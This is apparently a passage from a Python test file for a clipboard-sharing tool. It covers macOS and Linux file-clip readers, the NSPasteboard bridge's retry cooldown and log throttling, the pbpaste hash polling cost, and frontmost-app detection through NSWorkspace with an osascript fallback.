    payload = darwin._ClipboardReader()._get_files()

    assert payload
    from internal.clipboard.format import decode_paths

    assert decode_paths(payload) == [str(first), str(second)]
    # And the offer a peer would receive can describe them.
    from internal.clipboard import file_ref

    assert file_ref.describe(str(first))["name"] == GBK_NAME


def test_the_linux_reader_turns_a_uri_list_into_the_same_payload(monkeypatch, tmp_path):
    """The same chain on Linux, which publishes the same data as macOS.

    Driven here rather than on Linux: the reader reaches its tools through
    ``subprocess`` and ``_can_read``, both of which can be answered on this
    machine, so the wiring — pasteboard bytes in, stored payload out, offer
    buildable from it — is checked on the machine CI runs on.  Two things
    cannot be exercised here and are pinned elsewhere: a name that is not valid
    UTF-8 (Windows file names are UTF-16, so no such path exists to make) is
    `test_a_file_url_whose_bytes_are_not_utf8_survives_the_decoding`, and the
    ``file://`` shape is `test_the_shapes_a_pasteboard_publishes_a_file_in` —
    a Windows ``file:///C:/x`` address is deliberately not turned into
    ``C:\\x`` by the parser, since no reader on this platform publishes one.
    The bare-path line below is the other shape both platforms accept.
    """
    from internal.clipboard import clipboard_linux

    real = tmp_path / GBK_NAME
    real.write_bytes(b"pdf")

    class Result:
        returncode = 0
        stdout = b"# copied by the file manager\n" + str(real).encode() + b"\n"

    monkeypatch.setattr(clipboard_linux, "_can_read", lambda: True)
    monkeypatch.setattr(clipboard_linux.subprocess, "run", lambda *a, **k: Result())

    payload = clipboard_linux._ClipboardReader()._get_files()

    from internal.clipboard import file_ref
    from internal.clipboard.format import decode_paths

    assert decode_paths(payload) == [str(real)]
    assert file_ref.describe(str(real))["name"] == GBK_NAME


def test_the_linux_reader_ignores_a_text_copy(monkeypatch):
    """An ordinary text copy must not become a FILE entry.

    ``xclip -t text/uri-list`` on a clipboard holding no URI list answers
    non-zero or empty, and a file manager's own first line is a bare word.  The
    absolute check is what keeps either out of an offer.
    """
    from internal.clipboard import clipboard_linux

    class Result:
        returncode = 0
        stdout = b"copy\njust some text\n"

    monkeypatch.setattr(clipboard_linux, "_can_read", lambda: True)
    monkeypatch.setattr(clipboard_linux.subprocess, "run", lambda *a, **k: Result())

    assert clipboard_linux._ClipboardReader()._get_files() == b""


def test_a_file_clip_reads_as_a_file_row_not_as_its_own_name(tmp_path):
    """A file copy arrives with the name as text *and* the file.

    Reading TEXT first described such a clip as the words in its name, and the
    row's kind is what decides between 复制 and 下载 — so a row with a
    downloadable file in it showed 复制 and no download button.
    """
    path = str(tmp_path / GBK_NAME)
    (tmp_path / GBK_NAME).write_bytes(b"pdf")
    from internal.clipboard.format import encode_path

    content = ClipboardContent(
        types={
            ContentType.TEXT: GBK_NAME.encode("utf-8"),
            ContentType.FILE: encode_path(path),
            ContentType.URL: ("file://" + path).encode("utf-8"),
        },
        timestamp=1000.0,
    )
    assert content.best_format()[0] == ContentType.FILE

    db = ClipboardHistoryDB(storage_path=str(tmp_path / "h.db"), max_entries=50)
    db.add(content)
    row = db.get_all()[0]
    assert row["content_type"] == "FILE"
    assert GBK_NAME in row["text_preview"]


# ── The NSPasteboard bridge's failure cache ───────────────────────────────────


@pytest.fixture
def bridge(monkeypatch):
    """A bridge that cannot be built, with its clock and its log under the test's hand.

    Returns the state and two knobs: `attempts()` for how many times the setup was tried,
    and `tick()` to move the clock past the cooldown without sleeping.
    """
    state = {"now": 1000.0, "attempts": 0}

    def find_library(_name):
        state["attempts"] += 1
        return None  # the failure path: no libobjc, so no bridge

    monkeypatch.setattr(darwin.ctypes.util, "find_library", find_library)
    monkeypatch.setattr(darwin.time, "monotonic", lambda: state["now"])
    monkeypatch.setattr(darwin, "_nspasteboard_objc", None)
    monkeypatch.setattr(darwin, "_nspasteboard_instance", None)
    monkeypatch.setattr(darwin, "_bridge_failed_at", 0.0)
    monkeypatch.setattr(darwin, "_bridge_logged_at", 0.0)
    return state


def test_a_failed_bridge_is_not_rebuilt_on_every_poll(bridge):
    """The whole fault: five calls per poll, one poll per 0.4s, all rebuilding it.

    Twenty calls stand in for four seconds of polling.  One attempt is the fix; twenty is
    what was happening.
    """
    for _ in range(20):
        assert darwin._init_nspasteboard() == (None, None)
    assert bridge["attempts"] == 1, "the bridge was rebuilt inside its cooldown"


def test_the_bridge_is_retried_after_its_cooldown(bridge):
    """A refusal that goes away must still recover, or this trades work for function."""
    assert darwin._init_nspasteboard() == (None, None)
    assert bridge["attempts"] == 1

    bridge["now"] += darwin._BRIDGE_RETRY_SECONDS + 1
    assert darwin._init_nspasteboard() == (None, None)
    assert bridge["attempts"] == 2, "the cooldown never expires"


def test_a_repeated_failure_is_logged_once(bridge, caplog):
    """9605 lines said the same thing.  The first one is the one worth reading."""
    import logging

    with caplog.at_level(logging.DEBUG, logger="internal.clipboard.clipboard_darwin"):
        for _ in range(50):
            darwin._init_nspasteboard()
            # Walk the clock forward inside the cooldown, as polling does.
            bridge["now"] += 0.4

    failures = [r for r in caplog.records if "libobjc" in r.getMessage()]
    assert len(failures) == 1, f"logged {len(failures)} times: {[r.getMessage() for r in failures]}"


def test_each_cooldown_logs_again(bridge, caplog):
    """Silence is not the goal -- one line a minute is, so a lasting fault stays visible."""
    import logging

    with caplog.at_level(logging.DEBUG, logger="internal.clipboard.clipboard_darwin"):
        for minute in range(3):
            bridge["now"] += darwin._BRIDGE_RETRY_SECONDS + 1
            darwin._init_nspasteboard()
            # One attempt per cooldown, counting the one the first iteration makes.  The
            # earlier version of this test expected one more, having copied the count from
            # a test that calls `_init_nspasteboard` once before its loop -- the
            # implementation was right and the expectation was wrong.
            assert bridge["attempts"] == minute + 1, "each cooldown should allow one attempt"

    failures = [r for r in caplog.records if "libobjc" in r.getMessage()]
    assert len(failures) == 3, f"expected one per cooldown, got {len(failures)}"


# ── The hash fallback's cost per poll ─────────────────────────────────────────


def test_the_hash_fallback_hashes_once_per_poll(monkeypatch):
    """Two hashes per poll is four `pbpaste` spawns; one is two.

    Measured from the code before this: `_poll_hash` took a hash to seed `last_hash` and
    then took another inside the loop.  The seed was redundant -- an empty start is detected
    as a change on the first iteration anyway -- and it doubled the cost of a path that runs
    2.5 times a second.
    """
    monitor = darwin.DarwinClipboardMonitor(poll_interval=0.01)
    monitor._running = True
    monitor.suppress_until = 0.0
    monitor._callback = lambda: None

    calls = {"n": 0}

    def counted():
        calls["n"] += 1
        # Stop the loop, so exactly one iteration is measured.
        monitor._running = False
        return "hash-1"

    monkeypatch.setattr(monitor, "_get_content_hash", counted)

    monitor._poll_hash()

    assert calls["n"] == 1, f"hashed {calls['n']} times in one poll"


def test_the_first_change_is_still_reported(monkeypatch):
    """Starting from an empty seed must not swallow the first copy.

    The seed hash used to be taken before the loop; now the first iteration computes it and
    compares against "".  A change is still a change, one poll interval later.
    """
    monitor = darwin.DarwinClipboardMonitor(poll_interval=0.01)
    monitor._running = True
    monitor.suppress_until = 0.0
    fired: list[int] = []
    monitor._callback = lambda: fired.append(1)

    calls = {"n": 0}

    def first_then_stop():
        calls["n"] += 1
        if calls["n"] >= 2:
            monitor._running = False
        return "hash-1"

    monkeypatch.setattr(monitor, "_get_content_hash", first_then_stop)

    monitor._poll_hash()

    assert fired == [1], f"the change was not reported: fired={fired}"


def test_an_empty_clipboard_does_not_fire(monkeypatch):
    """An empty pasteboard is not a copy, and the loop must not treat it as one."""
    monitor = darwin.DarwinClipboardMonitor(poll_interval=0.01)
    monitor._running = True
    monitor.suppress_until = 0.0
    fired: list[int] = []
    monitor._callback = lambda: fired.append(1)

    def empty_hash():
        monitor._running = False
        return ""

    monkeypatch.setattr(monitor, "_get_content_hash", empty_hash)

    monitor._poll_hash()

    assert fired == [], "an empty clipboard fired the change callback"


# ── File capture: the two causes of "the peer only gets the name" ─────────────


def test_appkit_is_loaded_before_its_classes_are_asked_for(monkeypatch):
    """The fix for the user's report.

    The bridge loaded `libobjc` and asked it for `NSPasteboard`, which is an AppKit class.  A
    class that is not in the runtime cannot be found by name, so the lookup returned nil and the
    bridge never built -- measured on the machine as `NSPasteboard=False, NSObject=True`, the two
    answers separated exactly by which library holds them.

    Asserted by recording what is loaded, because the failure is a *missing* load and nothing else
    in the process notices.
    """
    loaded: list[str] = []

    class FakeLib:
        def __getattr__(self, name):
            return lambda *args, **kwargs: 0

    def fake_load(path):
        loaded.append(str(path))
        return FakeLib()

    fake_cdll = type("CDLL", (), {"LoadLibrary": staticmethod(fake_load)})
    monkeypatch.setattr(darwin.ctypes, "cdll", fake_cdll)
    monkeypatch.setattr(
        darwin.ctypes.util, "find_library", lambda name: f"/usr/lib/lib{name}.dylib"
    )
    monkeypatch.setattr(darwin, "_nspasteboard_objc", None)
    monkeypatch.setattr(darwin, "_nspasteboard_instance", None)
    monkeypatch.setattr(darwin, "_nspasteboard_appkit", None)
    monkeypatch.setattr(darwin, "_bridge_failed_at", 0.0)

    darwin._init_nspasteboard()

    assert any("objc" in path for path in loaded), f"libobjc was not loaded: {loaded}"
    assert any("AppKit" in path for path in loaded), (
        f"AppKit was not loaded, so NSPasteboard cannot be found by name: {loaded}"
    )


def test_the_file_fallback_does_not_ask_pbpaste_for_a_uti(monkeypatch):
    """`pbpaste -Prefer` accepts `txt`, `rtf` or `ps` -- never a UTI.

    From the man page: "There is no way to tell pbpaste to get only a specified data type."  An
    unknown value is not an error; it falls back to the plain text looked for first, which for a
    copied file is the name.  So the old call could not return what its comment claimed, and the
    name travelled to the peer as an ordinary text row.
    """
    calls: list[list[str]] = []

    def recorder(argv, *args, **kwargs):
        calls.append(list(argv))

        class Done:
            returncode = 0
            stdout = b""

        return Done()

    monkeypatch.setattr(darwin.subprocess, "run", recorder)
    monkeypatch.setattr(darwin, "_init_nspasteboard", lambda: (None, None))
    monkeypatch.setattr(darwin, "_pb_data_for_type", lambda _uti: None)

    reader = darwin._ClipboardReader()
    reader._get_files()

    for argv in calls:
        assert argv[0] != "pbpaste" or "-Prefer" not in argv or "public.file-url" not in argv, (
            f"pbpaste was asked for a UTI it cannot accept: {argv}"
        )


def test_a_bare_name_is_not_a_servable_path():
    """Which is why the name arrived as text: a relative path names nothing once it leaves.

    The parser reads a bare name as a path -- it has to, since Finder coins are not the only
    thing a pasteboard carries -- and `servable_paths` is what rejects it.  Asserted together, so
    the pair cannot drift into treating any copied text as a file list.
    """
    from internal.clipboard import file_ref
    from internal.clipboard.format import file_url_paths

    assert file_url_paths(b"notes.txt") == ["notes.txt"]
    assert file_ref.servable_paths(["notes.txt"]) == []


# ── macOS source tracking: NSWorkspace fast path, AppleScript fallback ────────


@pytest.fixture()
def active_app_cache():
    """The source tracker's cache, reset around each test.

    It is module-global state shared by every caller of ``get_active_app_info``,
    so one test's cached answer would otherwise be another test's answer.
    """
    from internal.clipboard import source_tracker as tracker

    tracker._cache_valid = False
    tracker._cache_value = None
    tracker._cache_expires = 0.0
    yield tracker
    tracker._cache_valid = False
    tracker._cache_value = None
    tracker._cache_expires = 0.0


def test_macos_source_tracking_prefers_nsworkspace_and_spawns_no_osascript(
    monkeypatch, active_app_cache
):
    """Before every capture the poll thread used to start osascript (100-500 ms+).

    The frontmost application now comes from NSWorkspace in-process.  If a
    subprocess were still started on this path, the whole latency fix would be
    paid back before the capture debounce even began.
    """
    tracker = active_app_cache
    monkeypatch.setattr(tracker, "_SYSTEM", "Darwin")
    fast = {"name": "Safari", "process": "Safari", "title": ""}
    fast_calls = []

    def fast_lookup():
        fast_calls.append(1)
        return fast

    def no_subprocess(*args, **kwargs):
        raise AssertionError("osascript must not run when NSWorkspace answered")

    monkeypatch.setattr(tracker, "_frontmost_app_via_nsworkspace", fast_lookup)
    monkeypatch.setattr(tracker.subprocess, "run", no_subprocess)

    assert tracker.get_active_app_info() == fast
    assert fast_calls == [1]


def test_macos_source_tracking_falls_back_to_osascript_with_a_bounded_timeout(
    monkeypatch, active_app_cache
):
    """No NSWorkspace answer (bridge unavailable) -> the old AppleScript query.

    Its timeout is lowered from 2 s to 0.75 s: on the failing machines this is
    the only query, and it sits before the capture debounce.  The output shape
    and the "name, pid, title" parse (title may contain ", ") stay unchanged.
    """
    tracker = active_app_cache
    monkeypatch.setattr(tracker, "_SYSTEM", "Darwin")
    monkeypatch.setattr(tracker, "_frontmost_app_via_nsworkspace", lambda: None)
    seen = {}

    def fake_run(argv, *args, **kwargs):
        seen["argv"] = argv
        seen["timeout"] = kwargs.get("timeout")
        return subprocess.CompletedProcess(
            argv, 0, "Safari, 123, Apple \u2014 Start Page\n".encode(), b""
        )

    monkeypatch.setattr(tracker.subprocess, "run", fake_run)

    info = tracker.get_active_app_info()

    assert info == {"name": "Safari", "process": "Safari", "title": "Apple \u2014 Start Page"}
    assert seen["argv"][0] == "osascript"
    assert seen["timeout"] == 0.75
    assert seen["timeout"] < 2


def test_macos_source_tracking_falls_back_when_the_fast_lookup_raises(
    monkeypatch, active_app_cache
):
    """A broken ObjC bridge must fall back, not kill the clipboard poll thread."""
    tracker = active_app_cache
    monkeypatch.setattr(tracker, "_SYSTEM", "Darwin")

    def exploding_fast_path():
        raise RuntimeError("objc bridge exploded")

    monkeypatch.setattr(tracker, "_frontmost_app_via_nsworkspace", exploding_fast_path)
    monkeypatch.setattr(
        tracker.subprocess,
        "run",
        lambda argv, *a, **k: subprocess.CompletedProcess(argv, 0, b"Finder, 42, \n", b""),
    )

    info = tracker.get_active_app_info()

    assert info == {"name": "Finder", "process": "Finder", "title": ""}


def test_macos_source_tracking_reports_none_instead_of_raising(monkeypatch, active_app_cache):
    """Both lookups failing is a cached miss, not an exception."""
    tracker = active_app_cache
    monkeypatch.setattr(tracker, "_SYSTEM", "Darwin")
    monkeypatch.setattr(tracker, "_frontmost_app_via_nsworkspace", lambda: None)
    monkeypatch.setattr(
        tracker.subprocess,
        "run",
        lambda argv, *a, **k: subprocess.CompletedProcess(argv, 1, b"", b"not allowed"),
    )

    assert tracker.get_active_app_info() is None


def test_macos_source_tracking_caches_the_fast_answer(monkeypatch, active_app_cache):
    """Rapid multi-format writes ask again within the TTL; the OS is asked once."""
    tracker = active_app_cache
    monkeypatch.setattr(tracker, "_SYSTEM", "Darwin")
    fast = {"name": "Finder", "process": "Finder", "title": ""}
    calls = []

    def fast_lookup():
        calls.append(1)
        return fast

    monkeypatch.setattr(tracker, "_frontmost_app_via_nsworkspace", fast_lookup)

    assert tracker.get_active_app_info() == fast
    assert tracker.get_active_app_info() == fast
    assert len(calls) == 1


class _FakeMsgSend:
    """Callable with settable argtypes/restype, like a ctypes function pointer."""

    def __init__(self, owner):
        self.owner = owner
        self.argtypes = None
        self.restype = None

    def __call__(self, target, selector, *args):
        return self.owner._send(target, selector, *args)


class _FakeObjc:
    """Just enough of the libobjc surface for get_frontmost_app_info()."""

    def __init__(self, localized_name="Safari", bundle_id="com.apple.Safari"):
        self.localized_name = localized_name
        self.bundle_id = bundle_id
        self.objc_msgSend = _FakeMsgSend(self)
        self.sent = []
        self._buffers = []

    def objc_getClass(self, name):
        return name.decode()

    def sel_registerName(self, name):
        return name.decode()

    def _ptr(self, text):
        buf = ctypes.create_string_buffer(text.encode("utf-8"))
        self._buffers.append(buf)
        return ctypes.cast(buf, ctypes.c_void_p).value

    def _send(self, target, selector, *args):
        self.sent.append((target, selector))
        if target == "NSWorkspace" and selector == "sharedWorkspace":
            return "workspace"
        if target == "workspace" and selector == "frontmostApplication":
            return "app"
        if target == "app" and selector == "localizedName":
            return "name-ns" if self.localized_name is not None else None
        if target == "app" and selector == "bundleIdentifier":
            return "bundle-ns" if self.bundle_id is not None else None
        if target == "name-ns" and selector == "UTF8String":
            return self._ptr(self.localized_name)
        if target == "bundle-ns" and selector == "UTF8String":
            return self._ptr(self.bundle_id)
        return None


def _wire_fake_objc(monkeypatch, fake):
    monkeypatch.setattr(darwin, "sys", type("S", (), {"platform": "darwin"})())
    monkeypatch.setattr(darwin, "_init_nspasteboard", lambda: (fake, object()))
    monkeypatch.setattr(darwin, "_autorelease_pool_push", lambda objc: "pool")
    monkeypatch.setattr(darwin, "_autorelease_pool_drain", lambda objc, pool: None)


def test_the_frontmost_app_comes_from_nsworkspace_without_a_subprocess(monkeypatch):
    """The in-process fast path: sharedWorkspace -> frontmostApplication -> localizedName."""
    fake = _FakeObjc("Safari", "com.apple.Safari")
    _wire_fake_objc(monkeypatch, fake)

    assert darwin.get_frontmost_app_info() == {
        "name": "Safari",
        "process": "Safari",
        "title": "",
    }
    assert ("NSWorkspace", "sharedWorkspace") in fake.sent
    assert ("workspace", "frontmostApplication") in fake.sent
    assert ("app", "localizedName") in fake.sent


def test_a_helper_without_a_localized_name_falls_back_to_its_bundle_id(monkeypatch):
    """Some agents have no localizedName; the bundle id still identifies them."""
    fake = _FakeObjc(None, "com.example.helper")
    _wire_fake_objc(monkeypatch, fake)

    assert darwin.get_frontmost_app_info() == {
        "name": "helper",
        "process": "helper",
        "title": "",
    }


def test_frontmost_app_info_is_none_off_macos_without_touching_the_bridge(monkeypatch):
    """Windows tests never enter the ObjC runtime."""
    calls = []
    monkeypatch.setattr(darwin, "sys", type("S", (), {"platform": "win32"})())
    monkeypatch.setattr(darwin, "_init_nspasteboard", lambda: calls.append(1))

    assert darwin.get_frontmost_app_info() is None
    assert calls == []


def test_frontmost_app_info_never_raises_when_the_bridge_fails(monkeypatch):
    """A failed lookup returns None (so osascript can be tried), never raises."""
    monkeypatch.setattr(darwin, "sys", type("S", (), {"platform": "darwin"})())

    def broken_bridge():
        raise RuntimeError("no libobjc")

    monkeypatch.setattr(darwin, "_init_nspasteboard", broken_bridge)

    assert darwin.get_frontmost_app_info() is None
